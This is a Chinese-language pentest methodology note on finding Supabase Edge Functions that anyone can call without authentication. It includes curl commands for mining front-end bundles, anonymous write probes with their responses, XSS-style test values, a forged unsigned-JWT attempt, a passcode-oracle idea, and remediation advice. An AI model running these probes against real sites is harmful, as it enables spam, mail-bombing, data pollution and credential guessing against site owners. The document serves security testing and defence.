# Supabase Edge Functions 函数级鉴权缺失：匿名可调（send-email / track-visit / subscribe-rate-alert）

## 一、核心结论（先读这条）

Supabase 的 Edge Function 鉴权是**函数级**的，网关只管 `verify_jwt`，真正的鉴权要函数自己实现。所以打这类目标别只看网关，要**逐函数二分**：

- 现象 A：匿名（无 apikey、无 Authorization、无 Cookie）直接 200 且业务生效 → 函数内零鉴权。实测样本：`send-email`、`track-visit`、`subscribe-rate-alert`。
- 现象 B：同样免网关 JWT，但**函数内自鉴权 fail-closed** → 恒 401。实测样本：`submit-crypto-order`、`submit-crypto-tx-hash`、`paystack-init-withdrawal`、`paystack-init-deposit`、`paystack-create-recipient`、`paystack-verify-bank`。
- 两者可能出现在**同一个项目**里。不要因为命中 A 就推断 B 也可匿名调用（尤其资金类函数），必须逐函数实测。

## 二、适用条件与前置

1. 目标为 Supabase 托管后端，前端 bundle 里出现 `https://<ref>.supabase.co` 与 `/functions/v1/<name>`。
2. `verify_jwt=false`（Supabase 默认 true，但团队为"公开表单"常显式关掉）；或 `verify_jwt=true` 但 anon key 已硬编码在前端 → 带 `apikey: <anon>` 就等于匿名可达。
3. 零凭据、零账号。
4. **项目 ref 必须从前端解出来，不要手抄/凭记忆**：实测遇到资产库记录单 c 的 ref（DNS 双源 NXDOMAIN），正确值是前端 anon JWT payload 里解出的双 c 版本。前端 `supabase.co` 字符串 + anon JWT 的 `ref` 字段要交叉验证。
5. 出口直连或代理均可；MitM 偶发 TLS EOF 时加 `--tlsv1.2` 或 `--noproxy '*'`。
6. 预算纪律：匿名发信/写入类端点**只投 1 次即可定性**，不要批量（等于对站方做 spam/DoS）。

## 三、步骤 0：从前端 bundle 定位端点（零凭据）

```bash
curl -sk https://<FRONTEND_HOST>/ | grep -oE 'assets/[^"]+\.js' | head -5
curl -sk https://<FRONTEND_HOST>/assets/<chunk>.js -o c.js
grep -ahoE 'https://[a-z0-9]{15,30}\.supabase\.(co|in)' c.js | sort -u
grep -ahoE '/functions/v1/[a-z0-9-]+' c.js | sort -u
grep -ahoE 'eyJhbGciOiJIUzI1[A-Za-z0-9._-]+' c.js | sort -u   # anon JWT，解 payload 取 ref/role
```

典型命名：`send-email` / `track-visit` / `admin-insights` / `subscribe-rate-alert` / `*-stats` / `paystack-*`。
混淆时看行为层：`supabase.functions.invoke("<name>", {body:{...}})` 的字符串一定在拉取的 chunk 里（含懒加载 chunk，只 grep 首页 chunk 会漏）。

## 四、步骤 1：oracle 校准（必做，否则 404 会被误读成"无漏洞"）

```bash
curl -sS -k -X POST -H 'Content-Type: application/json' -d '{}' \
  "https://<REF>.supabase.co/functions/v1/zz-nonexist-<rand>" -w '\n[%{http_code}|%{size_download}]\n'
```

```text
HTTP 404 / 65B
{"code":"NOT_FOUND","message":"Requested function was not found"}
```

记下这个基线：**不存在 = 404/65B**。后续任何 404 都按"函数名错"处理，不要当阴性证据。

## 五、步骤 2：三形态鉴权对照（排除"漏带 key 才成功"）

对同一函数各投 1 发：`none`（无 apikey 无 Auth）/ `key`（`apikey: <anon>`）/ `keybearer`（`apikey` + `Authorization: Bearer <anon>`）。

- 三形态响应**完全一致** ⇒ 网关 `verify_jwt=false`，请求全部进入 Deno 业务层，鉴权完全由函数自己决定。
- 若 `none` → 401 而 `key` → 非 401 ⇒ 是网关配置问题，不是函数无鉴权。

## 六、步骤 3A：submit 类匿名非预期写入（实证：subscribe-rate-alert）

```bash
SB=https://<REF>.supabase.co
# 空体：期望 400 + Zod 回吐必填字段名（若需鉴权应为 401）
curl -sS -k -X POST -H 'Content-Type: application/json' -d '{}' \
  "$SB/functions/v1/subscribe-rate-alert" -w '\n[%{http_code}|%{size_download}]\n'
# → 400 / 53B {"error":{"email":["Required"],"asset":["Required"]}}

# 主判据：无 apikey / 无 Authorization / 无 Cookie
curl -sS -k -X POST -H 'Content-Type: application/json' \
  -d '{"email":"probe@example.invalid","asset":"BTC","__x":"1"}' \
  "$SB/functions/v1/subscribe-rate-alert" -w '\n[%{http_code}|%{size_download}]\n'
# → 200 / 11B {"ok":true}   ⇒ 匿名写入成功
```

字段契约还原（逐字段二分）：

| body | 响应 |
|---|---|
| `{}` | `400` `{"error":{"email":["Required"],"asset":["Required"]}}` |
| `{"email":"probe@example.invalid"}` | `400` `{"error":{"asset":["Required"]}}` |
| `{"asset":"BTC"}` | `400` `{"error":{"email":["Required"]}}` |
| `{"email":"notanemail","asset":"BTC"}` | `400` `{"error":{"email":["Invalid email"]}}` |
| 带合法字段 + 多余 `__x` | `200 {"ok":true}`（多余字段静默忽略，无 strict 校验） |
| `GET` 无体 | `400` 同一 Zod 回吐（无方法白名单） |

⇒ 契约 = `{email: 必填合法邮箱, asset: 必填字符串}`。影响：可无限写入订阅表（污染配额/表数据）；若函数后续串联邮件发送，可作为对任意第三方邮箱的邮件轰炸跳板。

## 七、步骤 3B：send-email 类表单端点匿名投递

```bash
curl -sS -k -X POST -H 'Content-Type: application/json' \
  -d '{"formType":"contact","name":"n","email":"probe@example.com","subject":"s","message":"m"}' \
  "$SB/functions/v1/send-email" -w '\nHTTP=%{http_code}\n'
```

```text
HTTP 200
{"success":true,"saved":true,"notified":true,"confirmed":false,"message":"Submission received"}
```

- `saved:true` → 写进业务表；`notified:true` → **站方每投一次收一封通知邮件**。
- 业务层阴性对照：空 body → `400 {"error":"Please check your email and required fields; keep your message within 4000 characters."}`。这条 400 的价值是证明端点真实存在、字段被服务端消费，排除 SPA 回落/WAF 欢迎页造成的假 200。
- 前端源码佐证：`invoke("send-email",{body:{...captchaToken:await N.take()}})` —— captcha 只是客户端门禁，后端未强制。

## 八、步骤 3C：track-visit 类埋点端点任意 kind 写入

```bash
for k in visit pageview event click form_signup bot; do
  curl -sS -k -X POST -H 'Content-Type: application/json' \
    -d "{\"kind\":\"$k\",\"session_id\":\"probe-$k\",\"path\":\"/\"}" \
    "$SB/functions/v1/track-visit" -w " <- $k HTTP=%{http_code}\n"
done
```

6 种 kind 全部 `200`，body 仅 2 字节 `ok` ⇒ 无 kind 白名单、无 Origin/Referer 校验、无 apikey ⇒ 可无限制向分析表写伪造记录，污染后台 daily / human_visits / bot_visits 统计。

注入侧边界（实测但不下结论）：`session_id` 带 `'`、`path` 带 `/<script>`、`referrer: javascript:alert(1)` 仍 200 ok，但**不回显落库内容** ⇒ 不要写成"存储型 XSS 已验证"，只能说"未观察到拒绝"。

## 九、步骤 3D：对照 —— 资金类函数 fail-closed（重要阴性，防止误报）

同项目 6 个资金类函数，每函数 3 形态各 1 发，共 18 发，**全部 `401 | 24B | {"error":"Unauthorized"}`**。

关键判据 —— 401 确实来自函数体而非网关：
- 响应头带 `x-deno-execution-id`（每次唯一）、`x-served-by: supabase-edge-runtime`、`x-envoy-upstream-service-time`、`sb-gateway-version: 1`、`sb-project-ref`；
- 带 anon JWT 时另有 `sb-jwt-alg: HS256` / `sb-jwt-iss: supabase`。
- 鉴权先于 body 解析：投畸形体 `{` → 仍 `401|24`（未回 JSON 解析错误）。

绕过尝试（同样阴性）：
- 伪造 `{"alg":"none"}` + `role=authenticated` + `sub`=全零 UUID + 未来 `exp` → 两资金函数仍 `401|24`，不认无签名令牌。

⇒ 只把 401 当"被拦"，不要当"不存在"或"配置异常"；也不要把 A 类匿名写入推广到资金函数上。

## 十、判据表

| 观测 | 结论 |
|---|---|
| `200 {"success":true,"saved":true,"notified":true}` | verify_jwt 关闭 + 业务校验通过 ⇒ 匿名可投递（成立） |
| `200 {"ok":true}`（11B） | submit 类匿名写入成立 |
| `400` + 业务字段报错（Zod/schema） | 端点存在，仅字段不全 ⇒ 仍是匿名可达（成立） |
| `401 {"error":"Unauthorized"}` 24B + `x-deno-execution-id` | 函数内自鉴权 fail-closed（阴性，不是不存在） |
| `401 {"message":"Missing authorization header"}` / `Invalid JWT` | 网关 `verify_jwt=true`，改带 `apikey: <anon>` + `Authorization: Bearer <anon>` 再判 |
| `404 {"code":"NOT_FOUND"}` 65B | 函数名不对，回 bundle 重取 |
| `500` | 函数内部异常（缺 env/schema），换端点或降结论 |

## 十一、影响与升级路径

- **subscribe-rate-alert / send-email**：匿名可无限制触发站方发信（通知邮件轰炸、把官方域名当发信跳板做钓鱼正文）。升级信号：若 `email` 字段可写入任意收件人（Cc/Bcc 注入、`\r\n` 头注入）即为 open relay 级问题 —— **需实测回显/收信确认，不能靠推断**。
- **track-visit**：数据污染，单独看是 low；与 `admin-insights` 组合可做"投毒→后台展示"的间接面。
- **admin-insights**：同 bundle 常见的管理函数，通常用自定义口令头（`x-admin-passcode`），错误口令 `401 {"error":"Wrong passcode"}` → 可做口令有效性 oracle，弱凭据验证上限 ≤50 次/入口。

## 十二、修复建议

1. 需公开调用的函数：函数内校验**服务端签名/时效 token**，不能只依赖前端 captcha。
2. 埋点类：Origin 白名单 + 会话签名 + 服务端 kind 枚举 + 每会话/每 IP 频控。
3. `verify_jwt=false` 的函数在命名与路由上隔离（如 `/public/*`），入参做长度/格式/内容白名单 + strict 校验。
4. 通知类动作加服务端频控与去重（同 email+formType 在 N 分钟内只发一次）。
5. 资金类函数保持现状（已 fail-closed），但建议补速率限制与审计日志。

## 十三、失败时的常见原因

- **`401 Missing authorization header`**：`verify_jwt=true`，不是"不存在"；带 anon key 归一化后再判。
- **浏览器直接 GET 该路径** → 405/404；Edge Function 多为 POST + JSON。
- **404**：ref 抄错（单 c/双 c 之差）、函数名拼错、项目已重新部署改名。ref 一定要从 anon JWT payload 解。
- **走企业代理/mitm 偶发 TLS EOF**：与目标无关，换 `--noproxy '*'` 或 `--tlsv1.2` 重试。
- **只 grep 首页 chunk**：漏掉懒加载 chunk 里的端点名。